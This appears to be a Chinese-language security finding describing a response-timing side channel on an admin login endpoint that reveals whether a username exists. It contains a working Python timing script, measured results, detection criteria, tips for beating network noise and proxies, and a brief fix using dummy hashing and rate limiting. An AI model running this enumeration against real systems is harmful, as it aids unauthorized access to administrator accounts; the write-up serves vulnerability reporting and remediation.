# 管理后台登录接口响应时间侧信道 → 管理员用户名枚举

## 结论
`POST https://<host>/admin/auth/login`（JSON `{"username":..,"password":..}`）对存在用户与不存在用户返回**完全相同的** 401 / 31B `{"error":"invalid credentials"}`，但耗时稳定相差 ≈60ms：

- 存在用户（admin）：median 0.2682s，p25 0.2679 / p75 0.2684（n=15）
- 不存在用户（9 个候选 + 3 个随机名）：0.2082–0.2085s，p25–p75 落在 207.9–209.1ms（均 n=15）
- 两组四分位区间完全不重叠 → 单名 15 次采样即可判定
- 195 次测量 + 400 次口令尝试无 429 / 无锁定 / 无延时递增 → 枚举不受速率限制

语义解释：只有用户名命中才执行一次口令哈希比对（≈60ms），未命中直接短路返回。

## 前置
1. 目标管理端公网可达，无需任何账号。
2. 发送端到目标网络稳定（抖动 <5ms 最佳）；不要在 CDN/代理后测（本实例记录代理对该域名返回 502，必须直连：`requests.trust_env=False` 或 `curl --noproxy '*'`）。
3. 固定一个错误口令，所有采样复用。

## 脚本（串行交错采样）
```python
import requests, time, json, random, string, statistics, sys

URL   = sys.argv[1]                                   # https://<host>/admin/auth/login
USERS = sys.argv[2].split(',')                        # 候选名
PW    = 'WrongPass-NotReal-000!'                      # 固定错误口令
N     = 15                                            # 每名采样次数

rnd = ''.join(random.choice(string.ascii_lowercase) for _ in range(8))
USERS += ['zz'+rnd+'a', 'zz'+rnd+'b', 'zz'+rnd+'c']   # 随机阴性对照

s = requests.Session()
s.trust_env = False                                   # 关键：绕开本机代理（代理回包会污染时序）
s.headers.update({'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/json'})

rows = []
for _ in range(N):                                    # 交错采样，抗网络漂移
    for u in USERS:
        t0 = time.perf_counter()
        try:
            r = s.post(URL, json={'username': u, 'password': PW}, timeout=20)
            el = time.perf_counter() - t0
            rows.append({'user': u, 'status': r.status_code, 'elapsed': round(el, 4),
                         'len': len(r.content), 'body': r.text[:80]})
        except Exception as e:
            rows.append({'user': u, 'error': str(e)[:120]})
        time.sleep(0.55)

for u in USERS:
    v = sorted(r['elapsed'] for r in rows if r['user'] == u and 'elapsed' in r)
    if v:
        print(f"{u:24s} n={len(v):2d} median={statistics.median(v):.4f} "
              f"p25={v[len(v)//4]:.4f} p75={v[3*len(v)//4]:.4f} max={v[-1]:.4f}")
```

## 判据
| 观察 | 判定 |
|---|---|
| 候选名 median 显著高于随机对照（本例 ≈268ms vs ≈208ms）且 p25/p75 不重叠 | 用户名存在 |
| median 与随机对照落在同一区间（≈208ms） | 不存在 |
| 所有响应体/状态码相同 | 正常（本类漏洞本就不回显差异，只能靠时序） |

## 常见失败原因 / 噪声源
- 边缘层（CDN / 反代）在中间做了缓存或 502 → 时序全是噪声，改直连源站。
- 每组连续跑完再跑下一组 → 网络漂移被误判为用户差异；必须交错采样。
- 并发请求 → 服务端排队，差值被淹没；串行 + 固定 sleep。
- 只比对状态码/响应体 → 全阴性，误判「无枚举」。
- 目标对存在用户也做恒定时间比较（dummy hash）时差值为 0 → 该路线不通，转错误码/找回密码接口。
- 存在用户名耗时不升反降 → 可能是失败计数落盘/加锁，需换判据或降频。

## 修复建议
用户名不存在时也执行一次等价的 dummy 哈希比对（constant-time 语义），并对登录接口做速率限制与失败计数。